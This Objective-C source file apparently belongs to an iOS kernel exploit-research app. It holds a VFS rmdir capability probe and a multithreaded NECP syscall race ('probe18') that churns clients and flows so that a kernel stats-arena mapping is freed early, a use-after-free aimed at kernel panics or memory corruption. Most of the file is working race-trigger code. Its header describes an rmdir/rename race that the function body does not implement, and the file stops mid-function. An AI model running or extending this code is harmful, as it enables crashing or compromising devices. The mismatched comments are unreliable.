// ProbeVNLink.m
//
// vnode_link_lock / vnode_suspend protocol probe - CVE-2026-132409 candidate
// (iOS 27.3 VFS rework: VL_SUSPENDED wait in vnode_link_lock, stricter
//  vnode_suspend returning EBUSY, vnode_drain_with_timeout, v_owner handling).
//
// Old (27.0.1 / 27.2) code in rmdir_remove_orphaned_appleDouble() inlines
// vnode_suspend() as:
//
//     if (unlocked v_lflag & VL_SUSPENDED) -> *restart_flag=1; return EBUSY;
//     spin_lock(v_lock);
//     if (v_owner == NULL) { v_lflag |= VL_SUSPENDED; v_owner = current; }
//     unlock;
//     return 0;            <-- when v_owner != NULL it silently returns SUCCESS
//
// Two threads calling rmdir(2) on the SAME directory (only "._*" entries, so
// both first get ENOTEMPTY) can both pass the unlocked VL_SUSPENDED check:
// thread A sets v_owner=A; thread B then sees v_owner != NULL, skips setting
// VL_SUSPENDED, yet still returns 0 and runs VNOP_OPEN / VNOP_READDIR /
// unlink1("._*") / VNOP_CLOSE + retry VNOP_RMDIR concurrently WITHOUT holding
// the suspension. 27.3 makes vnode_suspend return EBUSY(0x10) on
// VL_SUSPENDED|VL_DRAIN|VL_TERMINATE or v_owner != NULL (caller sets
// restart_flag and retries after tsleep("rm AD",1)), and makes
// vnode_link_lock sleep on &vp->v_iocount ("vnode_link_lock_suspended") while
// VL_SUSPENDED is set (and vnode_suspend waits on VE_LINKCHANGE).
//
// ProbeVNLink()      : safe, single-threaded capability check.
// ProbeVNLinkRace()  : risky, v3.
//   Phase 0 (control): 6 threads concurrently rmdir() an EMPTY directory.
//                      Checks whether APFS ever returns 0 to >=2 callers on its
//                      own (idempotent re-rmdir); expected multi-ok = 0.
//   Phase 1 (control): 6 threads concurrently rmdir() a directory containing a
//                      normal file (must all get ENOTEMPTY).
//   Phase 2 (main)   : every epoch rebuilds D with K "._*" files, then releases
//                      8 rmdir(D) workers and 2 rename workers together.
//                      Rename workers do rename(D,D2) then rename(D2,D): this
//                      makes vnode_link_lock(D) race with the orphan-cleanup
//                      vnode_suspend(D) that 27.3 now mutually excludes.
//                      Flags epochs where rmdir() returned 0 for >=2 workers,
//                      or where a rename and an rmdir on the same vnode both
//                      succeeded, or where a rename-back and rmdir both
//                      succeeded. Flags a hang with a watchdog.
//
// Everything happens inside the app's own Documents directory.

#import <Foundation/Foundation.h>
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <limits.h>
#import <stdio.h>
#import <string.h>
#import <stdlib.h>
#import <stdint.h>
#import <stdatomic.h>
#import <sys/stat.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef O_UNIQUE
#define O_UNIQUE 0x00002000
#endif
#ifndef ENOTCAPABLE
#define ENOTCAPABLE 93
#endif

// ---- shared helpers -------------------------------------------------------

static double vnl_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static int vnl_create(const char *path, size_t bytes) {
    int fd = open(path, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) return -1;
    if (bytes) {
        char buf[64];
        memset(buf, 'A', sizeof buf);
        size_t off = 0;
        while (off < bytes) {
            size_t n = (bytes - off) < sizeof buf ? (bytes - off) : sizeof buf;
            if (write(fd, buf, n) != (ssize_t)n) break;
            off += n;
        }
    }
    close(fd);
    return 0;
}

static int vnl_fill_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        if (vnl_create(p, 1) != 0) return -1;
    }
    return 0;
}

static void vnl_wipe_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        unlink(p);
    }
    rmdir(dir);
}

// ---- safe capability probe ------------------------------------------------

void ProbeVNLink(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnlink: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_cap"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    const char *b = base.UTF8String;
    char dirA[PATH_MAX], dirB[PATH_MAX], dirC[PATH_MAX], fileF[PATH_MAX];
    snprintf(dirA, sizeof dirA, "%s/ad", b);
    snprintf(dirB, sizeof dirB, "%s/ctl", b);
    snprintf(dirC, sizeof dirC, "%s/uq", b);
    snprintf(fileF, sizeof fileF, "%s/f", b);

    // --- A: rmdir on a dir containing only "._*" files (orphan appleDouble cleanup)
    mkdir(dirA, 0700);
    vnl_fill_orphans(dirA, 4);
    errno = 0;
    double t0 = vnl_now();
    int rA = rmdir(dirA);
    double dtA = (vnl_now() - t0) * 1e6;
    int eA = errno;
    BOOL existsA = (access(dirA, F_OK) == 0);
    [[ProbeLog shared] log:@"vnlink: A orphan-rmdir -> ret=%d errno=%d(%s) exists=%d  (%.0f us)",
        rA, eA, strerror(eA), existsA ? 1 : 0, dtA];
    if (rA == 0 && !existsA) {
        [[ProbeLog shared] log:@"vnlink: A PATH HIT - orphan appleDouble cleanup ran (vnode_suspend + unlink1 + retry rmdir)"];
    } else if (eA == ENOTEMPTY) {
        [[ProbeLog shared] log:@"vnlink: A NOT HIT - rmdir returned ENOTEMPTY, appleDouble cleanup did not remove the files on this volume"];
    } else {
        [[ProbeLog shared] log:@"vnlink: A unexpected result - inspect before racing"];
    }
    if (existsA) vnl_wipe_orphans(dirA, 4);

    // --- B: control - normal file, rmdir must stay ENOTEMPTY
    mkdir(dirB, 0700);
    char nb[PATH_MAX];
    snprintf(nb, sizeof nb, "%s/normal.txt", dirB);
    vnl_create(nb, 1);
    errno = 0;
    int rB = rmdir(dirB);
    int eB = errno;
    [[ProbeLog shared] log:@"vnlink: B control-rmdir(normal file) -> ret=%d errno=%d(%s) (expect -1/66)",
        rB, eB, strerror(eB)];
    unlink(nb); rmdir(dirB);

    // --- C: O_UNIQUE capability on the directory
    mkdir(dirC, 0700);
    errno = 0;
    int fdC = open(dirC, O_RDONLY | O_UNIQUE);
    int eC = errno;
    if (fdC >= 0) {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> fd=%d (vnode_hasmultipath EARLY-OUT for VDIR; dir link_lock not reached by this route)", fdC];
        close(fdC);
    } else {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> -1 errno=%d(%s)%s",
            eC, strerror(eC), eC == ENOTCAPABLE ? "  [ENOTCAPABLE = vnode_hasmultipath reached vnode_link_lock on the dir]" : ""];
    }
    rmdir(dirC);

    // --- D: O_UNIQUE on a regular file (always goes through vnode_link_lock)
    vnl_create(fileF, 1);
    errno = 0;
    int fdD = open(fileF, O_RDONLY | O_UNIQUE);
    int eD = errno;
    [[ProbeLog shared] log:@"vnlink: D open(file, O_UNIQUE) -> %s errno=%d(%s) (regular file: hasmultipath always takes vnode_link_lock)",
        fdD >= 0 ? "ok" : "-1", eD, strerror(eD)];
    if (fdD >= 0) close(fdD);

    [fm removeItemAtPath:base error:nil];
    [[ProbeLog shared] log:@"vnlink: capability done"];
}

// ---- risky v18 probe: NECP stats-arena race - safe post-join probes + mapping monitor ----
//
// probe17 (KRWProbe commit 5c68e5a, run 49580112837) ran 20s of the 384-flow
// burst cycle vs 6 flow-cycle adders cleanly (burst cyc=878 add=337470 rm=878
// all 0 err; adders cyc=1053856 af=rf=1053857 all 0 err) and logged through
// "B burst worker joined" at 23:48:20, then produced NO further log line
// ("closing fd now" missing).  The next statement in probe17 was the direct
// volatile read of probe_uaddr, so the most likely failure is SIGSEGV because
// the stats-arena mapping at probe_uaddr had already been unmapped during the
// churn (arena reaped/rotated or freed early).  A ProbeLog line is fsync'd
// synchronously, so any missing line marks the exact faulting call.
//
// probe18 keeps the exact probe17 Phase A + Phase B churn, and makes the
// end-of-run observation safe + diagnostic:
//   - mach_vm_read_overwrite(uaddr) returns KERN_INVALID_ADDRESS for an
//     unmapped page instead of delivering SIGSEGV; mach_vm_region gives the
//     containing VM region (base/size); mincore vec still gives residency.
//   - A 50ms monitor thread samples probe_uaddr during the whole churn and logs
//     every mapped/unmapped transition with elapsed ms and burst/add counters,
//     so a mid-run unmap (rotation via delayed necp_close_empty_arenas_tcall or
//     premature necp_arena_info_free) is timestamped.
//   - After joining the churn workers, and before close, a fresh client+stats
//     flow is added to reveal the *current* active arena ("late_uaddr"):
//     same VM region as probe_uaddr => same arena; different/unmapped old =>
//     old arena was destroyed mid-run and late_uaddr is the right close oracle.
//   - close(fd) then: if net undercount D>=1 exists -> close-path free/stale
//     release panic (nai_use_count>0) or active VERIFY(>=2); clean close with
//     late_vec bit0=1 => overcount leak D<0; bit0=0 => final D=0.
// Phase A validates the safe helpers before/after close (mapped vec=135,
// safe=1, region_rc=0 vs unmapped vec=128, safe=-1, region_rc=-1).

#include <sys/mman.h>
#include <sched.h>
#include <mach/mach.h>
#include <mach/mach_vm.h>
#include <mach/vm_region.h>

#define SYS_NECP_OPEN 501
#define SYS_NECP_CLIENT_ACTION 502

#define P18_STATS_SIZE 168u
#define P18_CCLIENT_FLOWS 4
#define P18_BURST_FLOWS 384
#define P18_ADDER_WORKERS 6

struct p18_warg {
    int kind;
    int idx;
    int fd;
    uint8_t cid[16];
    uint8_t regid[16];
};

static atomic_int g_p18_stop;
static atomic_long g_p18_add_client_ok, g_p18_add_client_err;
static atomic_long g_p18_add_flow_ok, g_p18_add_flow_stats, g_p18_add_flow_err;
static atomic_long g_p18_rm_flow_ok, g_p18_rm_flow_err;
static atomic_long g_p18_rm_client_ok, g_p18_rm_client_err;
static atomic_long g_p18_cycles, g_p18_sched_calls, g_p18_bogus_ok, g_p18_sched_other;
static atomic_long g_p18_burst_cycles, g_p18_burst_add_ok, g_p18_burst_add_stats, g_p18_burst_add_err, g_p18_burst_rm_ok, g_p18_burst_rm_err;

static atomic_int g_p18_mon_stop;
static atomic_long g_p18_mon_checks, g_p18_mon_mapped, g_p18_mon_unmapped, g_p18_mon_first_unmapped_ms;
static double g_p18_t0;


static int p18_uuid_nonzero(const uint8_t *p) {
    for (int i = 0; i < 16; i++) {
        if (p[i]) return 1;
    }
    return 0;
}

static int p18_uuid_equal(const uint8_t *a, const uint8_t *b) {
    return memcmp(a, b, 16) == 0;
}

static long p18_add_client(int fd, uint8_t *cid) {
    memset(cid, 0, 16);
    uint8_t params[9];
    params[0] = 250;                 // NECP_CLIENT_PARAMETER_FLAGS
    uint32_t tlvlen = 4;
    uint32_t flagsv = 0;
    memcpy(params + 1, &tlvlen, 4);
    memcpy(params + 5, &flagsv, 4);
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 1, cid, (size_t)16, params, (size_t)9);
}

static long p18_add_flow(int fd, const uint8_t *cid, uint8_t *buf) {
    memset(buf, 0, 60);
    uint16_t flags = 0;
    uint16_t sc = 1;
    memcpy(buf + 32, &flags, 2);
    memcpy(buf + 34, &sc, 2);
    uint32_t st = 1, sv = 1, ss = P18_STATS_SIZE;   // TCP, ver 1, size 168
    memcpy(buf + 36, &st, 4);
    memcpy(buf + 40, &sv, 4);
    memcpy(buf + 44, &ss, 4);
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 17, cid, (size_t)16, buf, (size_t)60);
}

static long p18_remove_flow(int fd, const uint8_t *regid) {
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 18, regid, (size_t)16, NULL, (size_t)0);
}

static long p18_remove_client(int fd, const uint8_t *cid) {
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 2, cid, (size_t)16, NULL, (size_t)0);
}

static long p18_remove_bogus(int fd) {
    static const uint8_t bogus[16] = {
        0xde, 0xad, 0xbe, 0xef, 0x11, 0x22, 0x33, 0x44,
        0x55, 0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb, 0xcc
    };
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 2, bogus, (size_t)16, NULL, (size_t)0);
}

static void *p18_worker(void *arg) {
    struct p18_warg *wa = (struct p18_warg *)arg;
    int fd = wa->fd;

    if (wa->kind == 0) {
        // client-cycle: ADD client, 4 stats flows, REMOVE client
        while (!atomic_load(&g_p18_stop)) {
            uint8_t cid[16];
            long r = p18_add_client(fd, cid);
            int e = errno;
            if (r != 0) {
                atomic_fetch_add(&g_p18_add_client_err, 1);
                if (e == ENOENT || e == EINVAL || e == EBADF) usleep(20);
                continue;
            }
            atomic_fetch_add(&g_p18_add_client_ok, 1);
            for (int k = 0; k < P18_CCLIENT_FLOWS; k++) {
                uint8_t buf[60];
                long fr = p18_add_flow(fd, cid, buf);
                if (fr == 0) {
                    atomic_fetch_add(&g_p18_add_flow_ok, 1);
                    uint64_t su = 0;
                    memcpy(&su, buf + 52, 8);
                    if (su) atomic_fetch_add(&g_p18_add_flow_stats, 1);
                } else {
                    atomic_fetch_add(&g_p18_add_flow_err, 1);
                    break;
                }
            }
            long rr = p18_remove_client(fd, cid);
            if (rr == 0) atomic_fetch_add(&g_p18_rm_client_ok, 1);
            else atomic_fetch_add(&g_p18_rm_client_err, 1);
            atomic_fetch_add(&g_p18_cycles, 1);
        }
    } else if (wa->kind == 1) {
        // flow-cycle on persistent client: REMOVE_FLOW, ADD_FLOW(+stats)
        int have = p18_uuid_nonzero(wa->regid);
        while (!atomic_load(&g_p18_stop)) {
            if (have) {
                long rr = p18_remove_flow(fd, wa->regid);
                int re = errno;
                if (rr == 0) {
                    atomic_fetch_add(&g_p18_rm_flow_ok, 1);
                    have = 0;
                } else {
                    atomic_fetch_add(&g_p18_rm_flow_err, 1);
                    if (re == ENOENT) have = 0;
                    else { usleep(20); continue; }
                }
            }
            uint8_t buf[60];
            long fr = p18_add_flow(fd, wa->cid, buf);
            int fe = errno;
            if (fr == 0) {
                atomic_fetch_add(&g_p18_add_flow_ok, 1);
                uint64_t su = 0;
                memcpy(&su, buf + 52, 8);
                if (su) atomic_fetch_add(&g_p18_add_flow_stats, 1);
                memcpy(wa->regid, buf + 16, 16);
                have = p18_uuid_nonzero(wa->regid);
            } else {
                atomic_fetch_add(&g_p18_add_flow_err, 1);
                if (fe == ENOENT || fe == EINVAL) usleep(30);
            }
            atomic_fetch_add(&g_p18_cycles, 1);
        }
    } else {
        // scheduler: bogus REMOVE to hit the use_count==3 idle check
        while (!atomic_load(&g_p18_stop)) {
            long r = p18_remove_bogus(fd);
            int e = errno;
            atomic_fetch_add(&g_p18_sched_calls, 1);
            if (r == 0) atomic_fetch_add(&g_p18_bogus_ok, 1);
            else if (e != ENOENT) atomic_fetch_add(&g_p18_sched_other, 1);
        }
    }
    return NULL;
}

static void *p18_burst_worker(void *arg) {
    int fd = (int)(intptr_t)arg;
    while (!atomic_load(&g_p18_stop)) {
        uint8_t cid[16];
        memset(cid, 0, 16);
        long r = p18_add_client(fd, cid);
        if (r != 0 || !p18_uuid_nonzero(cid)) {
            atomic_fetch_add(&g_p18_burst_add_err, 1);
            usleep(20);
            continue;
        }
        for (int k = 0; k < P18_BURST_FLOWS; k++) {
            uint8_t buf[60];
            long fr = p18_add_flow(fd, cid, buf);
            if (fr == 0) {
                atomic_fetch_add(&g_p18_burst_add_ok, 1);
                uint64_t su = 0;
                memcpy(&su, buf + 52, 8);
                if (su) atomic_fetch_add(&g_p18_burst_add_stats, 1);
            } else {
                atomic_fetch_add(&g_p18_burst_add_err, 1);
                break;
            }
        }
        long rr = p18_remove_client(fd, cid);
        if (rr == 0) atomic_fetch_add(&g_p18_burst_rm_ok, 1);
        else atomic_fetch_add(&g_p18_burst_rm_err, 1);
        atomic_fetch_add(&g_p18_burst_cycles, 1);
    }
    return NULL;
}

static int p18_mapping_vec(uint64_t uaddr) {
    if (uaddr == 0) return -2;
    unsigned char vec[1] = { 0xFF };
    errno = 0;
    int r = mincore((void *)(uintptr_t)uaddr, (size_t)1, (char *)vec);
    if (r != 0) return -1;
    return (int)vec[0];   // bit0 = MINCORE_INCORE (page resident)
}

static int p18_mapping_present(uint64_t uaddr) {
    int v = p18_mapping_vec(uaddr);
    return (v >= 0 && (v & 1)) ? 1 : 0;
}

// Safe liveness/read probe: >0 means the page is mapped+readable (success),
// -k means kernel returned KERN_* code k (e.g. -1 = KERN_INVALID_ADDRESS),
// -999 means uaddr == 0.  Never faults user space.
static int p18_safe_read1(uint64_t uaddr) {
    if (uaddr == 0) return -999;
    uint8_t b = 0;
    mach_vm_size_t out = 0;
    kern_return_t kr = mach_vm_read_overwrite(mach_task_self(),
        (mach_vm_address_t)uaddr, (mach_vm_size_t)1,
        (mach_vm_address_t)(uintptr_t)&b, &out);
    if (kr == KERN_SUCCESS) return (out == 1) ? 1 : 2;
    return -(int)kr;
}

// VM region containing uaddr: 0 on success (base/size filled), -k on failure.
// base/size compare identifies whether two uaddrs live in the same mmap region.
static int p18_region_probe(uint64_t uaddr, uint64_t *base, uint64_t *size) {
    if (uaddr == 0) return -999;
    mach_vm_address_t a = (mach_vm_address_t)uaddr;
    mach_vm_size_t s = 0;
    vm_region_basic_info_data_64_t info;
    mach_msg_type_number_t cnt = VM_REGION_BASIC_INFO_COUNT_64;
    mach_port_t obj = MACH_PORT_NULL;
    kern_return_t kr = mach_vm_region(mach_task_self(), &a, &s, VM_REGION_BASIC_INFO_64,
        (vm_region_info_t)&info, &cnt, &obj);
    if (obj != MACH_PORT_NULL) {
        mach_port_deallocate(mach_task_self(), obj);
    }
    if (kr != KERN_SUCCESS) return -(int)kr;
    if (base) *base = (uint64_t)a;
    if (size) *size = (uint64_t)s;
    return 0;
}

static void *p18_monitor_thread(void *arg) {
    uint64_t ua = (uint64_t)(uintptr_t)arg;
    int last = -1;
    while (!atomic_load(&g_p18_mon_stop)) {
        int r = p18_safe_read1(ua);
        int v = p18_mapping_vec(ua);
        int mapped = (r > 0 || (v & 1)) ? 1 : 0;
        atomic_fetch_add(&g_p18_mon_checks, 1);
        if (mapped) atomic_fetch_add(&g_p18_mon_mapped, 1);
        else atomic_fetch_add(&g_p18_mon_unmapped, 1);
        if (mapped != last) {
            long ms = 0;
            if (g_p18_t0 > 0) {
                ms = (long)((vnl_now() - g_p18_t0) * 1000.0);
            }
            if (mapped == 0 && last == 1) {
                atomic_store(&g_p18_mon_first_unmapped_ms, ms);
            }
            [[ProbeLog shared] log:@"probe18: M state mapped=%d safe=%d vec=%d t=%ldms add{cyc=%ld,af=%ld} burst{cyc=%ld,add=%ld,rm=%ld}",
                mapped, r, v, ms,
                (long)atomic_load(&g_p18_cycles), (long)atomic_load(&g_p18_add_flow_ok),
                (long)atomic_load(&g_p18_burst_cycles), (long)atomic_load(&g_p18_burst_add_ok),
                (long)atomic_load(&g_p18_burst_rm_ok)];
            last = mapped;
        }
        usleep(50000);
    }
    return NULL;
}

static void p18_reset_counters(void) {
    atomic_store(&g_p18_add_client_ok, 0);
    atomic_store(&g_p18_add_client_err, 0);
    atomic_store(&g_p18_add_flow_ok, 0);
    atomic_store(&g_p18_add_flow_stats, 0);
    atomic_store(&g_p18_add_flow_err, 0);
    atomic_store(&g_p18_rm_flow_ok, 0);
    atomic_store(&g_p18_rm_flow_err, 0);
    atomic_store(&g_p18_rm_client_ok, 0);
    atomic_store(&g_p18_rm_client_err, 0);
    atomic_store(&g_p18_cycles, 0);
    atomic_store(&g_p18_sched_calls, 0);
    atomic_store(&g_p18_bogus_ok, 0);
    atomic_store(&g_p18_sched_other, 0);
    atomic_store(&g_p18_burst_cycles, 0);
    atomic_store(&g_p18_burst_add_ok, 0);
    atomic_store(&g_p18_burst_add_stats, 0);
    atomic_store(&g_p18_burst_add_err, 0);
    atomic_store(&g_p18_burst_rm_ok, 0);
    atomic_store(&g_p18_burst_rm_err, 0);
    atomic_store(&g_p18_mon_stop, 1);
    atomic_store(&g_p18_mon_checks, 0);
    atomic_store(&g_p18_mon_mapped, 0);
    atomic_store(&g_p18_mon_unmapped, 0);
    atomic_store(&g_p18_mon_first_unmapped_ms, -1);
}

void ProbeVNLinkRace(void) {
    [[ProbeLog shared] log:@"probe18: start (v17) NECP stats-arena race: 384-flow burst REMOVE releases vs ADD_FLOW retains"];

    // ================= Phase A: capability + mincore vec oracle baseline =================
    {
        errno = 0;
        long fd = syscall(SYS_NECP_OPEN, 0);
        int e = errno;
        [[ProbeLog shared] log:@"probe18: A necp_open(0) -> fd=%ld errno=%d", fd, e];
        if (fd >= 0) {
            uint8_t c1[16], c2[16];
            uint64_t su1 = 0;
            memset(c1, 0, 16);
            memset(c2, 0, 16);
            long r1 = p18_add_client((int)fd, c1);
            int e1 = errno;
            long r2 = p18_add_client((int)fd, c2);
            int e2 = errno;
            [[ProbeLog shared] log:@"probe18: A ADD c1 r=%ld e=%d nz=%d ; ADD c2 r=%ld e=%d nz=%d distinct=%d",
                r1, e1, p18_uuid_nonzero(c1), r2, e2, p18_uuid_nonzero(c2), !p18_uuid_equal(c1, c2)];
            if (r1 == 0 && r2 == 0) {
                uint8_t b1[60], b2[60];
                long f1 = p18_add_flow((int)fd, c1, b1);
                int fe1 = errno;
                uint64_t su2 = 0;
                memcpy(&su1, b1 + 52, 8);
                long f2 = p18_add_flow((int)fd, c2, b2);
                int fe2 = errno;
                memcpy(&su2, b2 + 52, 8);
                [[ProbeLog shared] log:@"probe18: A ADD_FLOW c1 r=%ld e=%d reg=%d stats=%d ; c2 r=%ld e=%d reg=%d stats=%d",
                    f1, fe1, p18_uuid_nonzero(b1 + 16), su1 != 0,
                    f2, fe2, p18_uuid_nonzero(b2 + 16), su2 != 0];
                if (su1) {
                    volatile uint8_t t1 = *(volatile uint8_t *)(uintptr_t)su1;
                    (void)t1;
                }
                if (su2) {
                    volatile uint8_t t2 = *(volatile uint8_t *)(uintptr_t)su2;
                    (void)t2;
                }
                [[ProbeLog shared] log:@"probe18: A pre vec su1=%d su2=%d mapped=%d/%d (vec bit0=1 while arena alive)",
                    p18_mapping_vec(su1), p18_mapping_vec(su2),
                    p18_mapping_present(su1), p18_mapping_present(su2)];
                {
                    uint64_t ab0 = 0, as0 = 0, ab1 = 0, as1 = 0;
                    int ar0 = p18_region_probe(su1, &ab0, &as0);
                    int ar1 = p18_region_probe(su2, &ab1, &as1);
                    [[ProbeLog shared] log:@"probe18: A pre safe su1=%d su2=%d region su1{rc=%d,base=%llu,size=%llu} su2{rc=%d,base=%llu,size=%llu}",
                        p18_safe_read1(su1), p18_safe_read1(su2), ar0, ab0, as0, ar1, ab1, as1];
                }
                if (f1 == 0 && p18_uuid_nonzero(b1 + 16)) {
                    long rr = p18_remove_flow((int)fd, b1 + 16);
                    int re = errno;
                    [[ProbeLog shared] log:@"probe18: A REMOVE_FLOW c1 r=%ld e=%d", rr, re];
                }
                if (f2 == 0 && p18_uuid_nonzero(b2 + 16)) {
                    long rr = p18_remove_flow((int)fd, b2 + 16);
                    int re = errno;
                    [[ProbeLog shared] log:@"probe18: A REMOVE_FLOW c2 r=%ld e=%d", rr, re];
                }
                long rc1 = p18_remove_client((int)fd, c1);
                int ec1 = errno;
                long rc2 = p18_remove_client((int)fd, c2);
                int ec2 = errno;
                [[ProbeLog shared] log:@"probe18: A REMOVE c1 r=%ld e=%d ; REMOVE c2 r=%ld e=%d", rc1, ec1, rc2, ec2];
            }
            close((int)fd);
            [[ProbeLog shared] log:@"probe18: A post close vec su1=%d mapped=%d (expect vec bit0=0 unmapped if nai freed; bit0=1 => leak)",
                p18_mapping_vec(su1), p18_mapping_present(su1)];
            {
                uint64_t pb = 0, ps = 0;
                int pr = p18_region_probe(su1, &pb, &ps);
                [[ProbeLog shared] log:@"probe18: A post close check su1: safe=%d vec=%d region_rc=%d",
                    p18_safe_read1(su1), p18_mapping_vec(su1), pr];
            }
        }
    }

    // ================= Phase B: burst REMOVE client (384 flows) vs adders =================
    {
        const double dur = 20.0;
        atomic_store(&g_p18_stop, 0);
        p18_reset_counters();

        errno = 0;
        int fd = (int)syscall(SYS_NECP_OPEN, 0);
        if (fd < 0) {
            [[ProbeLog shared] log:@"probe18: B necp_open failed errno=%d", errno];
            return;
        }
        uint64_t probe_uaddr = 0;
        static struct p18_warg wargs[P18_ADDER_WORKERS];
        memset(wargs, 0, sizeof(wargs));
        int pre_ok = 0;
        for (int i = 0; i < P18_ADDER_WORKERS; i++) {
            wargs[i].kind = 1;
            wargs[i].idx = i;
            wargs[i].fd = fd;
            uint8_t cid[16];
            uint8_t buf[60];
            memset(cid, 0, 16);
            long r = p18_add_client(fd, cid);
            int e = errno;
            if (r == 0 && p18_uuid_nonzero(cid)) {
                memcpy(wargs[i].cid, cid, 16);
                long f = p18_add_flow(fd, wargs[i].cid, buf);
                int fe = errno;
                if (f == 0) {
                    memcpy(wargs[i].regid, buf + 16, 16);
                    pre_ok++;
                    if (probe_uaddr == 0) {
                        uint64_t su = 0;
                        memcpy(&su, buf + 52, 8);
                        if (su) probe_uaddr = su;
                    }
                } else {
                    [[ProbeLog shared] log:@"probe18: B pre ADD_FLOW adder %d r=%ld e=%d", i, f, fe];
                }
            } else {
                [[ProbeLog shared] log:@"probe18: B pre ADD client adder %d r=%ld e=%d", i, r, e];
            }
        }
        [[ProbeLog shared] log:@"probe18: B fd=%d adders=%d pre_flow=%d burst_flows=%d probe_uaddr_nz=%d dur=%.0fs",
            fd, P18_ADDER_WORKERS, pre_ok, P18_BURST_FLOWS, probe_uaddr != 0, dur];

        pthread_t ath[P18_ADDER_WORKERS];
        int astarted = 0;
        for (int i = 0; i < P18_ADDER_WORKERS; i++) {
            if (pthread_create(&ath[i], NULL, p18_worker, &wargs[i]) == 0) astarted++;
        }
        pthread_t bth;
        int bstarted = (pthread_create(&bth, NULL, p18_burst_worker, (void *)(intptr_t)fd) == 0);
        [[ProbeLog shared] log:@"probe18: B started adders=%d burst=%d", astarted, bstarted];

        pthread_t mth;
        int mstarted = 0;
        atomic_store(&g_p18_mon_stop, 0);
        g_p18_t0 = vnl_now();
        if (probe_uaddr != 0) {
            mstarted = (pthread_create(&mth, NULL, p18_monitor_thread, (void *)(uintptr_t)probe_uaddr) == 0);
        }
        [[ProbeLog shared] log:@"probe18: B monitor started=%d addr=%llu", mstarted, probe_uaddr];

        double t0 = g_p18_t0;
        double tlast = t0;
        while ((vnl_now() - t0) < dur) {
            usleep(250000);
            double tl = vnl_now();
            if (tl - tlast >= 2.0 && (tl - t0) < (dur - 0.3)) {
                tlast = tl;
                [[ProbeLog shared] log:@"probe18: B t=%.1f/%.0fs burst{cyc=%ld,add=%ld,stats=%ld,aerr=%ld,rm=%ld,rerr=%ld} add{cyc=%ld,af=%ld,rf=%ld,err=%ld}",
                    tl - t0, dur,
                    (long)atomic_load(&g_p18_burst_cycles), (long)atomic_load(&g_p18_burst_add_ok),
                    (long)atomic_load(&g_p18_burst_add_stats), (long)atomic_load(&g_p18_burst_add_err),
                    (long)atomic_load(&g_p18_burst_rm_ok), (long)atomic_load(&g_p18_burst_rm_err),
                    (long)atomic_load(&g_p18_cycles), (long)atomic_load(&g_p18_add_flow_ok),
                    (long)atomic_load(&g_p18_rm_flow_ok), (long)atomic_load(&g_p18_add_flow_err)];
            }
        }
        [[ProbeLog shared] log:@"probe18: B churn loop done, stopping burst{cyc=%ld,add=%ld,stats=%ld,aerr=%ld,rm=%ld,rerr=%ld} add{cyc=%ld,af=%ld,rf=%ld,err=%ld}",
            (long)atomic_load(&g_p18_burst_cycles), (long)atomic_load(&g_p18_burst_add_ok),
            (long)atomic_load(&g_p18_burst_add_stats), (long)atomic_load(&g_p18_burst_add_err),
            (long)atomic_load(&g_p18_burst_rm_ok), (long)atomic_load(&g_p18_burst_rm_err),
            (long)atomic_load(&g_p18_cycles), (long)atomic_load(&g_p18_add_flow_ok),
            (long)atomic_load(&g_p18_rm_flow_ok), (long)atomic_load(&g_p18_add_flow_err)];
        atomic_store(&g_p18_stop, 241);
        for (int i = 0; i < P18_ADDER_WORKERS; i++) {
            if (i < astarted) pthread_join(ath[i], NULL);
        }
        [[ProbeLog shared] log:@"probe18: B adders joined"];
        if (bstarted) pthread_join(bth, NULL);
        [[ProbeLog shared] log:@"probe18: B burst worker joined"];

        atomic_store(&g_p18_mon_stop, 1);
        if (mstarted) pthread_join(mth, NULL);
        [[ProbeLog shared] log:@"probe18: B monitor stopped chk=%ld mapped=%ld unmapped=%ld first_unmapped_ms=%ld",
            (long)atomic_load(&g_p18_mon_checks), (long)atomic_load(&g_p18_mon_mapped),
            (long)atomic_load(&g_p18_mon_unmapped), (long)atomic_load(&g_p18_mon_first_unmapped_ms)];

        // SAFE post-join probes: never dereference probe_uaddr directly.
        [[ProbeLog shared] log:@"probe18: B post-join marker old_addr=%llu", probe_uaddr];
        int old_s = p18_safe_read1(probe_uaddr);
        int old_v = p18_mapping_vec(probe_uaddr);
        uint64_t old_base = 0, old_size = 0;
        int old_r = p18_region_probe(probe_uaddr, &old_base, &old_size);
        [[ProbeLog shared] log:@"probe18: B old check safe=%d vec=%d region_rc=%d base=%llu size=%llu",
            old_s, old_v, old_r, old_base, old_size];

        uint8_t late_cid[16];
        uint8_t late_buf[60];
        memset(late_cid, 0, 16);
        memset(late_buf, 0, 60);
        long late_ac = p18_add_client(fd, late_cid);
        int late_ace = errno;
        int late_ok = 0;
        long late_af = -1;
        int late_afe = 0;
        uint64_t late_uaddr = 0;
        if (late_ac == 0) {
            late_af = p18_add_flow(fd, late_cid, late_buf);
            late_afe = errno;
            if (late_af == 0) {
                memcpy(&late_uaddr, late_buf + 52, 8);
                late_ok = 1;
            }
        }
